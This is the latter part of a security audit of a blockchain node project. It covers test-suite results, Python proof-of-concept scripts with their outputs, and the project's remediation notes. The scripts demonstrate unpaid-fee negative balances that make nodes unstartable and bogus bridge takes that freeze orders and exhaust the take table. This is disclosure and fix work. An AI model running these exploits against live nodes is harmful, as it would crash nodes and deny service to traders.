| `.venv/bin/ruff check src tests` | `All checks passed!` |
| `.venv/bin/ruff format --check src tests` | `220 files already formatted` |
| `.venv/bin/mypy src` | `Success: no issues found in 102 source files` |
| `.venv/bin/pytest -q` | exits 0, no failures |
| `.venv/bin/pytest` (same selection, summary un-suppressed) | `1759 passed, 12 deselected, 1 warning in 58.64s` |

`addopts` already carries `-q`, so a command line that adds its own `-q` becomes
`-qq` and hides the summary and the pass count; the second row is the same
selection run with `-o addopts=` and the profile's marker expression, which is
where the numbers come from. The 1771 collected tests divide as 1725 under
`tests/unit`, 17 under `tests/property`, 15 under `tests/e2e`, 12 under
`tests/adversarial` and 2 under `tests/integration`; the 12 deselected are the
adversarial suite, and the two integration tests do run. The single warning is
`StarletteDeprecationWarning` from `fastapi.testclient` (third-party).

**The suite is green and both high-severity findings are absent from it.** That
is the useful conclusion here, and it is not a criticism of the tests — it is
where the regression tests belong:

- No test builds a transaction whose sender has a zero or sub-fee balance, so
  C-01 is invisible to a suite that always funds its actors.
- No test ages a take past its `eth_timelock`, so the take table's immortality
  (H-02) never shows up: every existing bridge test finishes its take inside one
  clock value.
- No test round-trips a block body through `State.snapshot` →
  `State.from_snapshot`, which is the invariant C-01 breaks and which would have
  caught it at any point since the fee debit was written.

Each finding's remediation section names the test that should join the suite.
Adding them before the 0.56.0 cut turns both defects from "found by an audit"
into "found by CI".


---

## Appendix A — Proof-of-concept listings

Each script imports the repository as-is and runs with
`.venv/bin/python <file>`, uses only public entry points and the same functions
the node calls, and prints the transcript quoted in the finding. Save the listing,
run it, compare. The listings are byte-identical to the scripts as they were run
with one exception: a comment in A.1 cited `block.py:1010-1021` and now reads
`block.py:1000-1009`, which is where the per-transaction
`validate_transaction`/`apply_transaction` loop sits at this commit.

### A.1 `poc_free_fee.py` — a fee the sender cannot pay (C-01)

```python
"""PoC: transaction types that never check the sender can pay ``tx.fee``.

Each case drives the same two calls ``apply_block_body`` makes for every body
transaction (``validate_transaction`` then ``apply_transaction``) on a state
whose only account has a spendable balance of zero.
"""

from __future__ import annotations

from types import SimpleNamespace

from sccp.chain.block import apply_block_body
from sccp.chain.state import State
from sccp.chain.tx import apply_transaction, sign_transaction, txid, validate_transaction
from sccp.chain.state import epoch_of
from sccp.config import DEVNET
from sccp.crypto.address import encode_address
from sccp.crypto.pq import hybrid_keypair_from_seed
from sccp.errors import SccpError
from sccp.protocol.models import Transaction, TxType

HEIGHT = 50
START = 1_700_000_000


def make_account(**account_fields: object) -> tuple[State, object, str]:
    keypair = hybrid_keypair_from_seed(b"\x01" * 32)
    address = encode_address(keypair.public_key_bytes, DEVNET)
    state = State(params=DEVNET, height=HEIGHT - 1, timestamps=[START])
    entry = state.ensure(address)
    entry.public_key = keypair.public_key_hex
    entry.balance = 0
    for name, value in account_fields.items():
        setattr(entry, name, value)
    return state, keypair, address


def sign(keypair: object, address: str, kind: TxType, payload: dict[str, object]) -> Transaction:
    unsigned = Transaction(
        network=DEVNET.network_id,
        type=kind,
        sender=address,
        nonce=0,
        fee=DEVNET.min_fee,
        payload=payload,
    )
    return sign_transaction(keypair, unsigned)  # type: ignore[arg-type]


def attempt(label: str, kind: TxType, payload: dict[str, object], **account_fields: object) -> None:
    state, keypair, address = make_account(**account_fields)
    tx = sign(keypair, address, kind, payload)
    print(f"\n=== {label} ({kind.value}) ===")
    print(f"  balance before .......... {state.account(address).balance}")
    print(f"  fee ..................... {tx.fee}")
    try:
        validate_transaction(tx, DEVNET, state, height=HEIGHT)
        print("  validate_transaction .... ACCEPTED")
    except SccpError as exc:
        print(f"  validate_transaction .... rejected: {exc}")
        return
    # Exactly what apply_block_body does per transaction (block.py:1000-1009).
    header = SimpleNamespace(height=HEIGHT)
    apply_block_body(state, DEVNET, header, transactions=(tx,))  # type: ignore[arg-type]
    after = state.account(address).balance
    print(f"  balance after ........... {after}")
    print(f"  txid .................... {txid(tx)[:16]}...")
    try:
        apply_transaction(state, sign(keypair, address, kind, payload), height=HEIGHT)
    except SccpError as exc:
        print(f"  replay .................. refused ({exc})")
    try:
        round_trip = State.from_snapshot(DEVNET, state.snapshot())
        print(f"  snapshot round-trip ..... ok (balance {round_trip.account(address).balance})")
    except SccpError as exc:
        print(f"  snapshot round-trip ..... RAISES {type(exc).__name__}: {exc}")


attempt(
    "withdraw_bond with an empty wallet",
    TxType.WITHDRAW_BOND,
    {},
    bonded=1_000_000,
    unbonding_height=1,
    registered_until_epoch=1_000,
)

attempt(
    "unregister with an empty wallet",
    TxType.UNREGISTER,
    {},
    bonded=DEVNET.min_bond,
    registered_until_epoch=1_000,
)

epoch = epoch_of(HEIGHT, DEVNET) + DEVNET.availability_lead
attempt(
    "availability with an empty wallet",
    TxType.AVAILABILITY,
    {"epoch": epoch, "max_games": 1, "commitment": "11" * 32},
    bonded=1_000_000,
    registered_until_epoch=epoch + 100,
)

# -- remove_liquidity: the validator never asks for the fee ------------------
from sccp.chain.state import Pool  # noqa: E402

state, keypair, address = make_account()
pool_id = "aa" * 32
state.pools[pool_id] = Pool(
    pool_id=pool_id,
    asset_a="bb" * 32,
    asset_b="cc" * 32,
    reserve_a=1_000_000_000,
    reserve_b=1_000_000_000,
    total_shares=100,
    shares={address: 100},
)
tx = sign(keypair, address, TxType.REMOVE_LIQUIDITY, {"pool_id": pool_id, "shares": 100})
print("\n=== remove_liquidity with an empty wallet (remove_liquidity) ===")
print(f"  balance before .......... {state.account(address).balance}")
try:
    validate_transaction(tx, DEVNET, state, height=HEIGHT)
    print("  validate_transaction .... ACCEPTED")
except SccpError as exc:
    print(f"  validate_transaction .... rejected: {exc}")
apply_block_body(state, DEVNET, SimpleNamespace(height=HEIGHT), transactions=(tx,))
print(f"  balance after ........... {state.account(address).balance}")
print(f"  pool still exists ....... {pool_id in state.pools}")

# -- reveal: same gap --------------------------------------------------------
from sccp.protocol.beacon import commitment  # noqa: E402
from sccp.protocol.models import Availability  # noqa: E402

state, keypair, address = make_account(registered_until_epoch=1_000)
reveal_epoch = epoch_of(HEIGHT, DEVNET) + 1
nonce = "22" * 32
state.availability = {
    reveal_epoch: {
        address: Availability(
            network=DEVNET.network_id,
            miner=address,
            epoch=reveal_epoch,
            max_games=1,
            commitment=commitment(address, reveal_epoch, nonce),
        )
    }
}
tx = sign(keypair, address, TxType.REVEAL, {"epoch": reveal_epoch, "nonce": nonce})
print("\n=== reveal with an empty wallet (reveal) ===")
print(f"  balance before .......... {state.account(address).balance}")
try:
    validate_transaction(tx, DEVNET, state, height=HEIGHT)
    print("  validate_transaction .... ACCEPTED")
except SccpError as exc:
    print(f"  validate_transaction .... rejected: {exc}")
apply_block_body(state, DEVNET, SimpleNamespace(height=HEIGHT), transactions=(tx,))
print(f"  balance after ........... {state.account(address).balance}")
```


Output:

```
=== withdraw_bond with an empty wallet (withdraw_bond) ===
  balance before .......... 0
  fee ..................... 1000
  validate_transaction .... ACCEPTED
  balance after ........... 999000
  txid .................... 6d7377adc8a7364a...
  snapshot round-trip ..... ok (balance 998000)

=== unregister with an empty wallet (unregister) ===
  balance before .......... 0
  fee ..................... 1000
  validate_transaction .... ACCEPTED
  balance after ........... -1000
  txid .................... 5257c2763b42565a...
  snapshot round-trip ..... RAISES StateError: account balance must be a non-negative integer

=== availability with an empty wallet (availability) ===
  balance before .......... 0
  fee ..................... 1000
  validate_transaction .... ACCEPTED
  balance after ........... -1000
  txid .................... 838858f89e3fb9cc...
  snapshot round-trip ..... RAISES StateError: account balance must be a non-negative integer

=== remove_liquidity with an empty wallet (remove_liquidity) ===
  balance before .......... 0
  validate_transaction .... ACCEPTED
  balance after ........... -1000
  pool still exists ....... False

=== reveal with an empty wallet (reveal) ===
  balance before .......... 0
  validate_transaction .... ACCEPTED
  balance after ........... -1000
```

`withdraw_bond` is the control: it has no fee check either, but it credits the
bond before the debit, so it ends positive and round-trips. The four types that
end negative are the defect. (The script's `apply_transaction` replay prints
nothing, because the applier does not re-check anything — it assumes
`validate_transaction` ran, which is exactly the assumption C-01 breaks at the
block level.)

### A.2 `poc_poisoned_snapshot.py` — the same state through real persistence (C-01)

```python
"""PoC: the persist/restart path on a state that carries a negative balance.

A block body that passes ``apply_block_body`` can leave an account at a negative
balance (see ``poc_free_fee.py``). ``State.snapshot`` still serialises it, so the
node writes it to the ``snapshots`` table; ``Storage.latest_snapshot`` then
refuses to load it, and ``restore_chain`` calls ``latest_snapshot`` unconditionally
on startup.
"""

from __future__ import annotations

import json
from types import SimpleNamespace

from sccp.chain import storage as storage_module
from sccp.chain.block import apply_block_body
from sccp.chain.state import State
from sccp.chain.storage import Storage
from sccp.chain.tx import sign_transaction
from sccp.config import DEVNET
from sccp.crypto.address import encode_address
from sccp.crypto.pq import hybrid_keypair_from_seed
from sccp.errors import SccpError
from sccp.protocol.models import Transaction, TxType

HEIGHT = 50
START = 1_700_000_000

keypair = hybrid_keypair_from_seed(b"\x04" * 32)
address = encode_address(keypair.public_key_bytes, DEVNET)

state = State(params=DEVNET, height=HEIGHT - 1, timestamps=[START])
entry = state.ensure(address)
entry.public_key = keypair.public_key_hex
entry.balance = 0
entry.registered_until_epoch = 1_000

tx = sign_transaction(
    keypair,
    Transaction(
        network=DEVNET.network_id,
        type=TxType.UNREGISTER,
        sender=address,
        nonce=0,
        fee=DEVNET.min_fee,
        payload={},
    ),
)
apply_block_body(state, DEVNET, SimpleNamespace(height=HEIGHT), transactions=(tx,))
print(f"balance at height {HEIGHT} ..... {state.account(address).balance}")
print(f"state root ................ {state.state_root()[:16]}...")

store = Storage(":memory:")
store._connection.execute(
    "INSERT INTO snapshots (height, hash, state_json) VALUES (?, ?, ?)",
    (HEIGHT, "00" * 32, json.dumps(state.snapshot())),
)
try:
    store.latest_snapshot(DEVNET)
    print("latest_snapshot ........... loaded")
except SccpError as exc:
    print(f"latest_snapshot ........... {type(exc).__name__}: {exc}")
print("restore_chain calls it ....", "unconditionally (storage.py:351)")
print("callers of restore_chain ..", "NodeService.create (service.py:502)")
```

Output:

```
balance at height 50 ..... -1000
state root ................ 7bba7909de5d9a15...
latest_snapshot ........... StorageError: stored snapshot at height 50 is corrupt: account balance must be a non-negative integer
restore_chain calls it .... unconditionally (storage.py:351)
callers of restore_chain .. NodeService.create (service.py:502)
```

The script writes the snapshots row exactly as `Storage.save_snapshot` would
(`json.dumps(state.snapshot())` into `snapshots(height, hash, state_json)`) and
then asks `latest_snapshot` to read it back. It never touches the loader's
happy path: the failure is the loader's own validation, not an injected error.


### A.3 `poc_order_freeze.py` — a free take freezes an order, and a hundred freeze the book (H-02)

```python
"""PoC: one unsigned-in-ETH take freezes a bridge order forever.

``verify_take`` checks only the taker's own signature and field formats; it never
consults Ethereum, so a take costs nothing but a keypair. ``OrderBook`` never
removes a take once stored, and both ``_prune`` and ``withdraw`` treat any stored
take as a live swap.
"""

from __future__ import annotations

from sccp.bridge.orders import OrderBook, sign_cancel, sign_order, sign_take
from sccp.config import DEVNET
from sccp.crypto.pq import hybrid_keypair_from_seed

NOW = 1_700_000_000
MAX_TAKES = 100

maker = hybrid_keypair_from_seed(b"\x02" * 32)
taker = hybrid_keypair_from_seed(b"\x03" * 32)
book = OrderBook()

order = sign_order(
    maker,
    DEVNET,
    maker_eth="0x" + "ab" * 20,
    give_amount=10_000,
    want_amount=str(10**16),
    min_sccp_timelock=0,
    expiry=NOW + 3_600,
    nonce=0,
)
digest = book.add(order, DEVNET, NOW)
print(f"order {digest[:16]}... listed: {[d[:16] for d, _ in book.list(NOW)]}")

# A take that names no ETH transaction at all (the hash is never checked).
bogus = sign_take(
    taker,
    DEVNET,
    order=digest,
    taker_eth="0x" + "cd" * 20,
    hashlock="11" * 32,
    eth_timelock=NOW + 3_600,
    sccp_timelock_height=10_000,
    eth_tx_hash="0x" + "22" * 32,
    nonce=0,
)
book.take(bogus, DEVNET, NOW)
print(f"bogus take {bogus.take_id[:16] if hasattr(bogus, 'take_id') else 'stored'}")

cancel = sign_cancel(maker, DEVNET, order=digest)
print(f"maker cancel outcome ..... {book.withdraw(cancel, DEVNET, NOW)}")

honest = sign_take(
    taker,
    DEVNET,
    order=digest,
    taker_eth="0x" + "ef" * 20,
    hashlock="33" * 32,
    eth_timelock=NOW + 3_600,
    sccp_timelock_height=10_000,
    eth_tx_hash="0x" + "44" * 32,
    nonce=1,
)
try:
    book.take(honest, DEVNET, NOW)
    print("honest take .............. accepted")
except Exception as exc:  # noqa: BLE001
    print(f"honest take .............. refused: {exc}")

# The order outlives its own expiry because a take still names it.
print(f"listed 1 year later ...... {[d[:16] for d, _ in book.list(NOW + 31_536_000)]}")
print(f"takes still stored ....... {len(book.takes)}")

# The take table is a global 100-slot budget that nothing ever frees.
filled = 0
for maker_index in range(10):
    spammer = hybrid_keypair_from_seed(bytes([0x10 + maker_index]) * 32)
    for order_index in range(10):
        spam_order = sign_order(
            spammer,
            DEVNET,
            maker_eth="0x" + "ab" * 20,
            give_amount=10_000,
            want_amount=str(10**16),
            min_sccp_timelock=0,
            expiry=NOW + 3_600,
            nonce=order_index,
        )
        try:
            new_digest = book.add(spam_order, DEVNET, NOW)
        except Exception as exc:  # noqa: BLE001
            print(f"order refused after {filled} takes: {exc}")
            break
        spam = sign_take(
            taker,
            DEVNET,
            order=new_digest,
            taker_eth="0x" + "cd" * 20,
            hashlock="11" * 32,
            eth_timelock=NOW + 3_600,
            sccp_timelock_height=10_000,
            eth_tx_hash="0x" + "22" * 32,
            nonce=1_000 + filled,
        )
        try:
            book.take(spam, DEVNET, NOW)
            filled += 1
        except Exception as exc:  # noqa: BLE001
            print(f"take refused after {filled} stored: {exc}")
            break

print(f"takes stored ............. {len(book.takes)}")
print(f"orders still listed ...... {len(book.list(NOW))}")

# A brand-new, honest order can no longer be taken by anyone on this node.
late_maker = hybrid_keypair_from_seed(b"\x77" * 32)
late_order = sign_order(
    late_maker,
    DEVNET,
    maker_eth="0x" + "ab" * 20,
    give_amount=10_000,
    want_amount=str(10**16),
    min_sccp_timelock=0,
    expiry=NOW + 3_600,
    nonce=0,
)
late_digest = book.add(late_order, DEVNET, NOW)
late_take = sign_take(
    taker,
    DEVNET,
    order=late_digest,
    taker_eth="0x" + "cd" * 20,
    hashlock="11" * 32,
    eth_timelock=NOW + 3_600,
    sccp_timelock_height=10_000,
    eth_tx_hash="0x" + "22" * 32,
    nonce=9_999,
)
try:
    book.take(late_take, DEVNET, NOW)
    print("late honest take ......... accepted")
except Exception as exc:  # noqa: BLE001
    print(f"late honest take ......... refused: {exc}")
print(f"late order still listed .. {[d[:16] for d, _ in book.list(NOW) if d == late_digest]}")
```

Output:

```
order 6602c2d3f5f8d8cf... listed: ['6602c2d3f5f8d8cf']
bogus take stored
maker cancel outcome ..... taken
honest take .............. refused: that order already has a taker
listed 1 year later ...... ['6602c2d3f5f8d8cf']
takes still stored ....... 1
take refused after 99 stored: too many takes are pending
takes stored ............. 100
orders still listed ...... 101
late honest take ......... refused: too many takes are pending
late order still listed .. ['78ced37ce87d4081']
```

Every step uses the real `OrderBook` and real hybrid signatures: no monkey
patching, no forged state, and the only thing the script does that a wallet does
not is pass an `eth_tx_hash` nobody ever locked against.

## Appendix B — Remediation (0.56.0)

This appendix is the project's, not the auditor's: the findings above are
reproduced unedited, and this is what shipped against them in 0.56.0. Four are
closed -- C-01, H-02, L-05 and I-06 -- and three are open on purpose, with the
reason each was left.

| Finding | Status | What changed | Test that pins it |
| --- | --- | --- | --- |
| C-01 | Closed | `validate_transaction` requires the sender's spendable balance to cover `tx.fee` for every type except the two that close a hash lock, and `apply_transaction` raises `StateError` rather than debiting an uncovered fee. `State.repair_negative_balances()` and `NetworkParams.balance_invariant_height` give a chain that already holds a debt a coordinated height at which every node forgets it, as part of applying that block. `restore_chain` treats a state snapshot as a cache and replays when it will not load. | `test_chain_tx.py::test_a_fee_the_sender_cannot_cover_is_refused_and_never_recorded_as_debt`, `::test_the_fee_rule_switches_on_at_the_height_its_upgrade_names`; `test_chain_state.py::test_a_debt_is_repaired_to_zero_and_then_round_trips`; `test_chain_block.py::test_the_fee_upgrade_forgets_a_debt_at_the_height_it_names`; `test_chain_storage.py::test_a_tampered_snapshot_is_ignored`, `::test_a_snapshot_holding_a_debt_is_dropped_and_the_blocks_still_load` |
| H-02 | Closed | `OrderBook._prune` drops a take once `eth_timelock` passes, `retire_swaps` drops one whose hash lock a block claimed or refunded, `MAX_TAKES_PER_TAKER` bounds one keypair at three, and `NodeService.submit_take` verifies the Ethereum leg through `verify_lock_receipt` when an endpoint is configured -- fail-closed, and skipped (with the relay documented as unverified) when it is not. | `test_bridge_orders.py::test_a_take_lapses_with_its_eth_leg_and_frees_the_order`, `::test_one_taker_cannot_hold_the_whole_book_hostage`, `::test_a_closed_htlc_retires_the_take_and_a_fill_retires_the_order`, `::test_a_block_that_settles_an_htlc_retires_the_take_it_filled`, `::test_the_node_refuses_a_take_whose_eth_leg_does_not_check_out`, `::test_a_node_without_an_eth_endpoint_relays_a_take_it_cannot_check`; `test_bridge_eth.py::test_verify_lock_receipt_admits_an_eth_leg_that_is_funded_and_deep_enough`, `::test_verify_lock_receipt_refuses_an_eth_leg_that_is_too_shallow_to_be_final`, `::test_verify_lock_receipt_refuses_a_leg_that_is_not_the_takes` |
| L-05 | Closed | `OrderBook` guards every mutation with its own re-entrant lock, so a FastAPI worker thread and block ingestion cannot interleave a read-modify-write on the book. It is a separate lock from the node's, because the node already holds its own when it calls in, and the order must not invert. | No test: an in-process race is not reproducible on demand. What the suite does cover is re-entrancy -- `take` calls `_prune` while holding the lock, so every take in `test_bridge_orders.py` would hang if the lock were not an `RLock`. |
| I-06 | Closed | The two order routes now say what the book can check: `POST /v1/orders` cannot verify a balance, and `POST /v1/orders/{order_id}/takes` cannot verify funding without an endpoint. | No test: `scripts/make_openapi_fixture.py` drops prose, so the contract fixture is byte-identical. The prose is reviewed in `docs/design/PROTOCOL.md`'s order-book section instead. |
| L-03 | Open | A slippage bound on a liquidity deposit changes what a deposited amount means, so it belongs with the DEX's next breaking change rather than a hardening release. Protection is unchanged: `added_shares` still credits the scarcer side at the pool's ratio in the block the deposit lands in, so an excess is the depositor's donation. | -- |
| L-04 | Open | Pruning a settled HTLC record changes the state trie, so it is a scheduled upgrade with a height gate, exactly like C-01's repair, and it needs its own archival story: a proof about a closed lock has to keep verifying for whoever still needs it. | -- |
| I-07 | Open | Naming yourself as beneficiary is a lock nobody can claim but you, and the amount it strands is the maker's or taker's own; it is a footgun, not a lever. It wants a wallet-side refusal, not a consensus rule. | -- |

### Why C-01 was not fixed the way this report proposed

The finding suggests `State.from_snapshot` clamp negative balances and log. That
was rejected, because clamping at load is a per-node repair: it changes the
ledger without a block, so a node that loaded the snapshot and a node that
replayed the blocks would derive different state roots from the same history, and
whichever one mined next would fork the chain.

The repair is therefore a consensus event with a height. `NetworkParams`
carries `balance_invariant_height`; `None` -- what every chain launched by this
tree gets -- means the fee rule has held since genesis, which is true for them
because the rule is the code that built the genesis state. A chain with real
history from before the rule names the first block under it, and that block
applies `repair_negative_balances` before its transactions, so every node books
the same root at the same height. Below the height, both versions validate
identically and old blocks replay to the roots they were built with.

`Account` still refuses a negative balance. Making it accept one would have
removed the loudest symptom of the bug while leaving the debt in the ledger --
`apply_transaction` raising `StateError` instead is the check that matters. What
the report is right about is the consequence: the debt made a node unstartable,
because the snapshot had already been written before anything read it back. That
is why the snapshot is now a cache: `restore_chain` logs an unusable snapshot and
replays the blocks, and every block it replays is still checked against the
`state_root` in its own header, so nothing is trusted that was not proved.

## Appendix C — Remediation (0.58.0): the pairing table

Also the project's, not the auditor's. This finding did not come from the pass
above: it came out of asking what the registration `endpoint` was still buying,
and the answer was a liveness bug wearing a diversity feature's clothes. It is
recorded here because it is the same class as C-01 and H-02 — a check that was
written, served, and never enforced against the thing that actually decides.

| | |
| --- | --- |
| **Finding** | The relay paired from `/v1/epochs/{e}`, which the node enriched with an off-chain `funder`/`subnet`/`asn` projection, and `protocol/pairing.py: _violates` swapped seats on those labels. The chain's roster — the epoch record — carries only the cooldown window, so `verify_pairing` recomputed a *different* matchup and `apply_block` refused the proof: the round's games could not settle. The trigger was ordinary rather than adversarial. `funder` was always populated (the sender of the first non-faucet `transfer`), so any two miners funded from one wallet collided, and `data/asn_table.json` shipped the hosting ranges (AWS `3.0.0.0/8`, Azure `20.0.0.0/8`, GCP `34.64.0.0/10`), so any two miners behind one cloud collided. A cluster is a minority by construction, which is exactly the Sybil shape the rule was meant to defend, so the feature punished the case it was built for. A second divergence sat beside it: `protocol/verification.py` built its `RosterEntry` *with* provenance, so `sccp verify` blessed matchups the block layer refused — the permissive answer was the user-facing one. |
| **Status** | Closed |
| **What changed** | The `endpoint` field is gone: `register`, `register_witness` and `update_registration` refuse the key, `Account` and `WitnessRecord` no longer have the attribute, and it left `state_root`, `AccountView`, the CLI, the wallet builders, the deploy scripts and the web wallet with it. `sccp.node.provenance`, `data/asn_table.json`, `--resolve-endpoints`, the `/v1/epochs/{e}` enrichment, `RosterEntry.{funder,subnet,asn}` and `RosterMember`'s matching fields are deleted. `pair()` now reads the beacon's score and the cooldown window and nothing else, which is what makes the relay's roster, the verifier's roster and the block's roster one object. Genesis documents and their pinned hashes were regenerated, because an account leaf changed. |
| **Why not keep the labels and drop the swaps** | Because serving them was the leak: `/v1/epochs/{e}` published a funding wallet and a host for every bonded identity, permanently enumerable, and nothing in the protocol could use them without emitting an unsettleable matchup. An indexer can still derive a funder from public `transfer` records and publish it; the protocol just does not ship the graph. |
| **Verified by** | A reproduction that runs the real `pairing_score`: with one funding wallet shared by two of four seats, the blind order paired `047v023` and `045v031` while the funder-aware order paired `045v023` and `047v031`, and `verify_pairing` against the blind roster returned `False` for both steered matchups — i.e. `apply_block` would have refused both. |
| **Test that pins it** | `test_pairing.py::test_a_round_pairs_strictly_by_score` (nothing but the score may reorder a round), `::test_a_cooldown_clash_is_accepted_when_no_swap_exists` (liveness still beats a nicety); `test_chain_tx.py::test_register_carries_no_network_location`, `::test_update_registration_cannot_set_an_endpoint`; `test_api.py::test_account_view_for_the_faucet` |
| **Residual** | Pairing is unpredictable and verifiable, not diverse. A split operator meets itself whenever the beacon draws it there, and `opponent_cooldown` is the only rule that pushes back. `WHITEPAPER.md` 10.5 and `ECONOMICS.md` 5 no longer claim otherwise. |


